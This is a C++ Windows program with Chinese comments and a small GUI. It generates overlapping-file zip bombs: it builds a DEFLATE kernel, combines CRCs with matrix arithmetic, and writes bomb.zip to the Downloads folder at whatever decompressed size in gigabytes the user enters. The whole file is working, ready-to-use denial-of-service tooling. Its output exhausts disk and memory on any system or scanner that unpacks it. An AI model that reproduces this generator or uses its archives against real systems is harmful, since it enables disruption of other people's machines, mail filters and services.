#ifndef UNICODE
#define UNICODE
#endif
#ifndef _UNICODE
#define _UNICODE
#endif

#include <windows.h>
#include <shlobj.h> // 用于获取下载文件夹路径
#include <string>
#include <vector>
#include <fstream>
#include <algorithm>
#include <cstdint>
#include <map>
#include <sstream>
#include <iomanip>

// 链接必要的库 (Visual Studio 中可以直接用 pragma，MinGW 需要命令行参数)
#pragma comment(lib, "user32.lib")
#pragma comment(lib, "shell32.lib")
#pragma comment(lib, "ole32.lib")

// ==========================================
// 1. Zip Bomb 核心算法部分 (精简版)
// ==========================================

const uint8_t CHOSEN_BYTE = 'a';
const std::string FILENAME_ALPHABET = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ";
const uint32_t CRC_POLY = 0xedb88320;

// 矩阵运算 (64位以容纳33位向量)
typedef std::vector<uint64_t> Matrix64;

uint64_t matrix_mul_vector64(const Matrix64& m, uint64_t v) {
    uint64_t r = 0;
    for (size_t shift = 0; shift < m.size(); ++shift) {
        if ((v >> shift) & 1) r ^= m[shift];
    }
    return r;
}

Matrix64 matrix_mul64(const Matrix64& a, const Matrix64& b) {
    Matrix64 result(a.size());
    for (size_t i = 0; i < b.size(); ++i) result[i] = matrix_mul_vector64(a, b[i]);
    return result;
}

Matrix64 identity_matrix64() {
    Matrix64 m(33);
    for (int i = 0; i < 33; ++i) m[i] = (1ULL << i);
    return m;
}

Matrix64 CRC_M0, CRC_MFLIP, CRC_M1;

void init_crc_matrices() {
    CRC_M0.resize(33);
    CRC_M0[0] = CRC_POLY;
    for (int i = 1; i < 32; ++i) CRC_M0[i] = (1ULL << (i - 1));
    CRC_M0[32] = (1ULL << 32);

    CRC_MFLIP.resize(33);
    for (int i = 0; i < 32; ++i) CRC_MFLIP[i] = (1ULL << i);
    CRC_MFLIP[32] = (1ULL << 32) + 1;

    CRC_M1 = matrix_mul64(CRC_M0, CRC_MFLIP);
}

Matrix64 precompute_crc_matrix_repeated(uint8_t b, size_t n) {
    Matrix64 m = identity_matrix64();
    for (int shift = 0; shift < 8; ++shift) {
        m = matrix_mul64(((b >> shift) & 1) ? CRC_M1 : CRC_M0, m);
    }
    Matrix64 accum = m;
    Matrix64 res = identity_matrix64();
    while (n > 0) {
        if (n & 1) res = matrix_mul64(res, accum);
        accum = matrix_mul64(accum, accum);
        n >>= 1;
    }
    return res;
}

uint32_t crc_matrix_apply(const Matrix64& m, uint32_t value) {
    uint64_t v_in = ((uint64_t)value ^ 0xffffffff) | (1ULL << 32);
    return (uint32_t)((matrix_mul_vector64(m, v_in) & 0xffffffff) ^ 0xffffffff);
}

std::map<size_t, Matrix64> crc_cache;
Matrix64 memo_crc_matrix_repeated_zero(size_t n) {
    if (crc_cache.find(n) != crc_cache.end()) return crc_cache[n];
    return crc_cache[n] = precompute_crc_matrix_repeated(0, n);
}

uint32_t crc_combine(uint32_t crc_prefix, uint32_t crc_remainder, const Matrix64& crc_matrix_zeroes) {
    return crc_matrix_apply(crc_matrix_zeroes, crc_prefix ^ 0xffffffff) ^ 0xffffffff ^ crc_remainder;
}

// BitBuffer & Huffman
class BitBuffer {
public:
    std::vector<uint8_t> done;
    uint32_t current = 0;
    int bit_pos = 0;
    void push(uint32_t x, int n) {
        while (n >= (8 - bit_pos)) {
            current |= (x << bit_pos) & 0xff;
            x >>= (8 - bit_pos);
            n -= (8 - bit_pos);
            done.push_back((uint8_t)current);
            current = 0;
            bit_pos = 0;
        }
        current |= (x << bit_pos) & 0xff;
        bit_pos += n;
    }
    void push_rev(uint32_t x, int n) {
        uint32_t mask = (1 << n) >> 1;
        while (mask > 0) {
            push((x & mask) ? 1 : 0, 1);
            mask >>= 1;
        }
    }
    std::vector<uint8_t> bytes() {
        std::vector<uint8_t> out = done;
        if (bit_pos != 0) out.push_back((uint8_t)current);
        return out;
    }
};

struct HuffmanCode { int code; int length; };

std::map<int, HuffmanCode> huffman_codes(const std::map<int, int>& sym_lengths) {
    std::map<int, int> bl_count, next_code;
    int max_len = 0;
    for (auto const& [s, l] : sym_lengths) { bl_count[l]++; max_len = max(max_len, l); }
    int code = 0;
    for (int l = 0; l < max_len; ++l) { code = (code + bl_count[l]) << 1; next_code[l + 1] = code; }
    std::map<int, HuffmanCode> res;
    std::vector<std::pair<int, int>> sorted;
    for (auto const& p : sym_lengths) sorted.push_back({ p.second, p.first });
    sort(sorted.begin(), sorted.end());
    for (auto const& p : sorted) { res[p.second] = { next_code[p.first], p.first }; next_code[p.first]++; }
    return res;
}

struct BulkDeflateResult {
    std::vector<uint8_t> data;
    size_t uncompressed_size;
    Matrix64 crc_matrix;
};

// 核心 Deflate 生成器
BulkDeflateResult bulk_deflate(uint8_t repeated_byte, size_t compressed_size) {
    std::map<int, int> cl_len = { {0,2}, {1,3}, {2,3}, {18,1} };
    std::map<int, int> ll_len = { {repeated_byte,2}, {256,2}, {285,1} };
    std::map<int, int> dist_len = { {0,1} };
    auto cl_codes = huffman_codes(cl_len);
    auto ll_codes = huffman_codes(ll_len);
    auto dist_codes = huffman_codes(dist_len);

    BitBuffer bits;
    bits.push(1, 1); bits.push(2, 2); // BFINAL=1, BTYPE=Dynamic
    bits.push(285 + 1 - 257, 5); bits.push(0 + 1 - 1, 5); // HLIT, HDIST
    int CL_ALPHABET[] = { 16, 17, 18, 0, 8, 7, 9, 6, 10, 5, 11, 4, 12, 3, 13, 2, 14, 1, 15 };
    int num_cl = 19;
    for (int i = 18; i >= 0; --i) if (cl_len.count(CL_ALPHABET[i])) { num_cl = i + 1; break; }
    bits.push(num_cl - 4, 4);
    for (int i = 0; i < num_cl; ++i) bits.push(cl_len.count(CL_ALPHABET[i]) ? cl_len[CL_ALPHABET[i]] : 0, 3);

    auto out_tree = [&](std::map<int, int>& sl) {
        int cur = 0;
        for (auto const& [sym, len] : sl) {
            int n = sym - cur;
            while (n >= 11) {
                int x = (n >= 149) ? 138 : (n < 138 ? n : n - 11);
                bits.push_rev(cl_codes[18].code, cl_codes[18].length); bits.push(x - 11, 7); n -= x;
            }
            while (n > 0) { bits.push_rev(cl_codes[0].code, cl_codes[0].length); n--; }
            bits.push_rev(cl_codes[len].code, cl_codes[len].length); cur = sym + 1;
        }
        };
    out_tree(ll_len); out_tree(dist_len);

    size_t n = 0;
    bits.push_rev(ll_codes[repeated_byte].code, ll_codes[repeated_byte].length); n++;
    bool even = (bits.bit_pos % 2 == 0);
    n += (8 - bits.bit_pos + 1) / 2 * 258;
    auto pfx = bits.bytes();

    bits = BitBuffer();
    if (!even) bits.push(dist_codes[0].code, dist_codes[0].length);
    while (bits.bit_pos + 5 <= 8) {
        bits.push_rev(ll_codes[285].code, ll_codes[285].length);
        bits.push(dist_codes[0].code, dist_codes[0].length); n += 258;
    }
    bits.push_rev(ll_codes[256].code, ll_codes[256].length);
    auto sfx = bits.bytes();
    size_t zeroes = compressed_size - pfx.size() - sfx.size();
    n += zeroes * 1032;

    std::vector<uint8_t> res = pfx;
    res.insert(res.end(), zeroes, 0);
    res.insert(res.end(), sfx.begin(), sfx.end());
    return { res, n, precompute_crc_matrix_repeated(repeated_byte, n) };
}

#pragma pack(push, 1)
struct LocalFileHeaderRaw {
    uint32_t sig = 0x04034b50; uint16_t ver = 20; uint16_t flg = 0; uint16_t meth = 8;
    uint16_t time = 0x6ca0; uint16_t date = 0x0548; uint32_t crc = 0;
    uint32_t csize = 0; uint32_t usize = 0; uint16_t namelen = 0; uint16_t extlen = 0;
};
struct CentralDirectoryHeaderRaw {
    uint32_t sig = 0x02014b50; uint16_t vmade = 20; uint16_t vneed = 20; uint16_t flg = 0;
    uint16_t meth = 8; uint16_t time = 0x6ca0; uint16_t date = 0x0548; uint32_t crc = 0;
    uint32_t csize = 0; uint32_t usize = 0; uint16_t namelen = 0; uint16_t extlen = 0;
    uint16_t comlen = 0; uint16_t disk = 0; uint16_t iattr = 0; uint32_t eattr = 0; uint32_t lfh = 0;
};
struct EOCDRaw {
    uint32_t sig = 0x06054b50; uint16_t disk = 0; uint16_t diskcd = 0;
    uint16_t entd = 0; uint16_t entt = 0; uint32_t cdsize = 0; uint32_t cdoff = 0; uint16_t comlen = 0;
};
#pragma pack(pop)

struct FileRecord {
    LocalFileHeaderRaw header;
    std::string filename;
    std::vector<uint8_t> data;
    Matrix64 crc_matrix;
};

std::string get_filename(int i) {
    std::string s;
    do { s.insert(0, 1, FILENAME_ALPHABET[i % 36]); i = i / 36 - 1; } while (i >= 0);
    return s;
}

uint32_t compute_standard_crc32(const uint8_t* buf, size_t len) {
    uint32_t c = 0xffffffff;
    for (size_t i = 0; i < len; i++) {
        c ^= buf[i];
        for (int j = 0; j < 8; j++) c = (c & 1) ? (0xedb88320 ^ (c >> 1)) : (c >> 1);
    }
    return c ^ 0xffffffff;
}

// 写入逻辑 (修改为写入文件流)
bool generate_bomb(const std::wstring& path, int num_files, int compressed_size) {
    std::ofstream out(path, std::ios::binary);
    if (!out) return false;

    // 1. 生成内核
    auto kernel = bulk_deflate(CHOSEN_BYTE, compressed_size);

    std::vector<FileRecord> files;
    FileRecord last_file;
    last_file.filename = get_filename(num_files - 1);
    last_file.data = kernel.data;
    last_file.crc_matrix = precompute_crc_matrix_repeated(0, kernel.uncompressed_size);
    last_file.header.csize = (uint32_t)kernel.data.size();
    last_file.header.usize = (uint32_t)kernel.uncompressed_size;
    last_file.header.crc = crc_matrix_apply(kernel.crc_matrix, 0);
    last_file.header.namelen = (uint16_t)last_file.filename.size();
    files.push_back(last_file);

    // 2. 递归引用 (Quoted Overlap)
    while (files.size() < (size_t)num_files) {
        FileRecord& next = files.back();
        std::vector<uint8_t> hb(sizeof(LocalFileHeaderRaw) + next.filename.size());
        memcpy(hb.data(), &next.header, sizeof(LocalFileHeaderRaw));
        memcpy(hb.data() + sizeof(LocalFileHeaderRaw), next.filename.data(), next.filename.size());

        size_t nquoted = hb.size();
        uint32_t crc_q = compute_standard_crc32(hb.data(), hb.size());
        uint32_t new_crc = crc_combine(crc_q, next.header.crc, next.crc_matrix);
        Matrix64 new_mat = matrix_mul64(next.crc_matrix, memo_crc_matrix_repeated_zero(nquoted));

        std::vector<uint8_t> qblock = { 0x00, (uint8_t)(nquoted & 0xFF), (uint8_t)(nquoted >> 8),
                                        (uint8_t)((nquoted ^ 0xFFFF) & 0xFF), (uint8_t)((nquoted ^ 0xFFFF) >> 8) };

        FileRecord newf;
        newf.filename = get_filename(num_files - 1 - files.size());
        newf.data = qblock;
        newf.crc_matrix = new_mat;
        newf.header.csize = (uint32_t)(qblock.size() + nquoted + next.header.csize);
        newf.header.usize = (uint32_t)(nquoted + next.header.usize);
        newf.header.crc = new_crc;
        newf.header.namelen = (uint16_t)newf.filename.size();
        files.push_back(newf);
    }

    // 3. 输出
    std::vector<CentralDirectoryHeaderRaw> cds;
    std::vector<std::string> cdfns;
    uint32_t offset = 0;

    for (int i = files.size() - 1; i >= 0; --i) {
        FileRecord& r = files[i];
        CentralDirectoryHeaderRaw cdh;
        cdh.crc = r.header.crc; cdh.csize = r.header.csize; cdh.usize = r.header.usize;
        cdh.namelen = r.header.namelen; cdh.lfh = offset;
        cds.push_back(cdh); cdfns.push_back(r.filename);

        out.write((char*)&r.header, sizeof(r.header)); offset += sizeof(r.header);
        out.write(r.filename.data(), r.filename.size()); offset += r.filename.size();
        out.write((char*)r.data.data(), r.data.size()); offset += r.data.size();
    }

    uint32_t cd_offset = offset;
    for (size_t i = 0; i < cds.size(); ++i) {
        out.write((char*)&cds[i], sizeof(cds[i]));
        out.write(cdfns[i].data(), cdfns[i].size());
        offset += sizeof(cds[i]) + cdfns[i].size();
    }

    EOCDRaw eocd;
    eocd.entd = (uint16_t)files.size(); eocd.entt = (uint16_t)files.size();
    eocd.cdsize = offset - cd_offset; eocd.cdoff = cd_offset;
    out.write((char*)&eocd, sizeof(eocd));
    out.close();
    return true;
}


// ==========================================
// 2. Win32 GUI 界面与逻辑控制
// ==========================================

#define ID_LABEL    101
#define ID_EDIT     102
#define ID_BUTTON   103

const int WINDOW_WIDTH = 320;
const int WINDOW_HEIGHT = 180;

// 获取 Downloads 文件夹路径
std::wstring GetDownloadsPath() {
    PWSTR path = NULL;
    // FOLDERID_Downloads GUID
    if (SUCCEEDED(SHGetKnownFolderPath(FOLDERID_Downloads, 0, NULL, &path))) {
        std::wstring result = path;
        CoTaskMemFree(path);
        return result;
    }
    return L"C:\\"; // Fallback
}

LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    static HFONT hFont;

    switch (msg) {
    case WM_CREATE: {
        hFont = (HFONT)GetStockObject(DEFAULT_GUI_FONT);
        RECT rcClient; GetClientRect(hwnd, &rcClient);
        int cw = rcClient.right, ch = rcClient.bottom;
        int editW = 300, editH = 25, btnW = 100, btnH = 30, totalH = 80;
        int startY = (ch - totalH) / 2;
        int centerX = (cw - editW) / 2;

        HWND hLabel = CreateWindowW(L"STATIC", L"请输入最终解压大小 (GB):", WS_CHILD | WS_VISIBLE,
            centerX, startY, editW, 20, hwnd, (HMENU)ID_LABEL, ((LPCREATESTRUCT)lParam)->hInstance, NULL);
        SendMessage(hLabel, WM_SETFONT, (WPARAM)hFont, TRUE);

        HWND hEdit = CreateWindowW(L"EDIT", L"", WS_CHILD | WS_VISIBLE | WS_BORDER | ES_AUTOHSCROLL | ES_NUMBER,
            centerX, startY + 25, editW, editH, hwnd, (HMENU)ID_EDIT, ((LPCREATESTRUCT)lParam)->hInstance, NULL);
        SendMessage(hEdit, WM_SETFONT, (WPARAM)hFont, TRUE);

        HWND hButton = CreateWindowW(L"BUTTON", L"确定", WS_CHILD | WS_VISIBLE | BS_PUSHBUTTON,
            (cw - btnW) / 2, startY + 60, btnW, btnH, hwnd, (HMENU)ID_BUTTON, ((LPCREATESTRUCT)lParam)->hInstance, NULL);
        SendMessage(hButton, WM_SETFONT, (WPARAM)hFont, TRUE);
        break;
    }
    case WM_COMMAND: {
        if (LOWORD(wParam) == ID_BUTTON) {
            // 1. 获取输入
            wchar_t buffer[100];
            GetDlgItemTextW(hwnd, ID_EDIT, buffer, 100);
            if (wcslen(buffer) == 0) {
                MessageBoxW(hwnd, L"请输入一个数字！", L"错误", MB_ICONERROR);
                return 0;
            }

            // 2. 解析 GB
            double targetGB = _wtof(buffer);
            if (targetGB <= 0) {
                MessageBoxW(hwnd, L"请输入大于 0 的数字！", L"错误", MB_ICONERROR);
                return 0;
            }

            // 3. 计算需要的文件数量
            // 我们使用的压缩参数 (compressed_size=21179) 产生的 Kernel 
            // 每一个文件的有效解压体积约为 21MB (对于 'a' 的 deflate)
            // 实际上 Uncompressed Size 约为 21820 * 1032 ≈ 22.5MB
            // 为简化计算，我们先运行一次 deflate 获得精确内核大小
            // 为了界面不卡顿，这里简单同步运行（实际应异步）

            HCURSOR hWaitCursor = LoadCursor(NULL, IDC_WAIT);
            SetCursor(hWaitCursor);

            init_crc_matrices();

            // 固定压缩参数，保证高压缩率
            int compressed_size = 21179;

            // 跑一次空的计算来获取单文件大小
            auto test_kernel = bulk_deflate(CHOSEN_BYTE, compressed_size);
            double bytes_per_file = (double)test_kernel.uncompressed_size;

            // 计算文件数量: (GB * 1024^3) / 单文件大小
            double total_bytes = targetGB * 1024.0 * 1024.0 * 1024.0;
            int num_files = (int)(total_bytes / bytes_per_file);
            if (num_files < 1) num_files = 1;

            // 4. 生成路径
            std::wstring downPath = GetDownloadsPath();
            std::wstring filePath = downPath + L"\\bomb.zip";

            // 5. 生成文件
            if (generate_bomb(filePath, num_files, compressed_size)) {
                SetCursor(LoadCursor(NULL, IDC_ARROW));

                std::wstringstream ss;
                ss << L"生成成功！\n\n";
                ss << L"目标: " << targetGB << L" GB\n";
                ss << L"包含文件数: " << num_files << L"\n";
                ss << L"文件路径: " << filePath << L"\n\n";
                ss << L"是否立即打开文件夹？";

                int ret = MessageBoxW(hwnd, ss.str().c_str(), L"完成", MB_YESNO | MB_ICONINFORMATION);
                if (ret == IDYES) {
                    ShellExecuteW(NULL, L"open", downPath.c_str(), NULL, NULL, SW_SHOWNORMAL);
                }
            }
            else {
                SetCursor(LoadCursor(NULL, IDC_ARROW));
                MessageBoxW(hwnd, L"生成文件失败，请检查权限。", L"错误", MB_ICONERROR);
            }
        }
        break;
    }
    case WM_DESTROY: PostQuitMessage(0); break;
    default: return DefWindowProc(hwnd, msg, wParam, lParam);
    }
    return 0;
}

int WINAPI wWinMain(HINSTANCE hInstance, HINSTANCE, PWSTR, int nCmdShow) {
    const wchar_t CLS[] = L"ZipBombGen";
    WNDCLASSW wc = { 0 };
    wc.lpfnWndProc = WndProc; wc.hInstance = hInstance; wc.lpszClassName = CLS;
    wc.hbrBackground = (HBRUSH)(COLOR_BTNFACE + 1); wc.hCursor = LoadCursor(NULL, IDC_ARROW);
    RegisterClassW(&wc);

    int sw = GetSystemMetrics(SM_CXSCREEN), sh = GetSystemMetrics(SM_CYSCREEN);
    int x = (sw - WINDOW_WIDTH) / 2, y = (sh - WINDOW_HEIGHT) / 2;

    HWND hwnd = CreateWindowW(CLS, L"ZipBomb 生成器", WS_OVERLAPPEDWINDOW & ~WS_THICKFRAME & ~WS_MAXIMIZEBOX,
        x, y, WINDOW_WIDTH, WINDOW_HEIGHT, NULL, NULL, hInstance, NULL);

    ShowWindow(hwnd, nCmdShow); UpdateWindow(hwnd);
    MSG msg; while (GetMessage(&msg, NULL, 0, 0)) { TranslateMessage(&msg); DispatchMessage(&msg); }
    return (int)msg.wParam;
}